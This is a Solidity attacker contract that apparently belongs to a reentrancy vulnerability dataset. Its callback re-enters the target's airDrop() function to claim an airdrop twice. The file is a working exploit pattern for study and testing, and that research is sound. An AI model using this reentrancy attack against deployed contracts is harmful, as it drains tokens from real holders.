pragma solidity ^0.4.24;

import "../dataset/reentrancy/modifier_reentrancy.sol";

contract ModifierReentrancyAttacker {
    bool hasBeenCalled;

    function supportsToken() external returns (bytes32) {
        if (!hasBeenCalled) {
            hasBeenCalled = true;
            ModifierEntrancy(msg.sender).airDrop();
        }
        return keccak256(abi.encodePacked("Nu Token"));
    }

    function attack(address token) public {
        ModifierEntrancy(token).airDrop();
    }

    function balanceOn(address token) public view returns (uint) {
        return ModifierEntrancy(token).tokenBalance(address(this));
    }
}
